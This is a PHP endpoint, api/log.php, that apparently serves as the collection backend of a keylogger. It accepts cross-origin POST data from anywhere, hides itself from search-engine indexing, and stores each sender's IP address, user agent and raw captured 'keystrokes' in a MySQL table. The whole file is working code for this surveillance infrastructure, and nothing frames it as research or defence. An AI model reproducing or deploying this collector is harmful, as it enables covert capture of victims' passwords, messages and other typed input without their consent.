<?php
// api/log.php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: POST");
header("Access-Control-Allow-Headers: Content-Type");
header("Content-Type: text/plain; charset=utf-8");

// Evitar indexación
header("X-Robots-Tag: noindex, nofollow", true);

require_once __DIR__ . '/../config.php';

function getRealIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return substr($_SERVER['HTTP_CLIENT_IP'], 0, 45);
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return substr(trim($ips[0]), 0, 45);
    }
    return substr($_SERVER['REMOTE_ADDR'], 0, 45);
}

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    exit("Método no permitido");
}

// Leer datos (raw o desde $_POST)
$raw = file_get_contents('php://input');
if (empty($raw) && isset($_POST['data'])) {
    $raw = $_POST['data'];
}

if (empty($raw)) {
    http_response_code(400);
    exit("Error: No se recibieron datos");
}

$ip = getRealIP();
$user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'N/A';

// Conexión y guardado
try {
    $conn = new mysqli($servername, $username, $password, $dbname);
    $conn->set_charset("utf8mb4");

    $stmt = $conn->prepare("INSERT INTO logs (ip_address, user_agent, keystrokes) VALUES (?, ?, ?)");
    $stmt->bind_param("sss", $ip, $user_agent, $raw);

    if ($stmt->execute()) {
        echo "OK: Registro guardado";
    } else {
        http_response_code(500);
        echo "Error DB: " . $stmt->error;
    }

    $stmt->close();
    $conn->close();
} catch (Exception $e) {
    http_response_code(500);
    echo "Error: " . $e->getMessage();
}
?>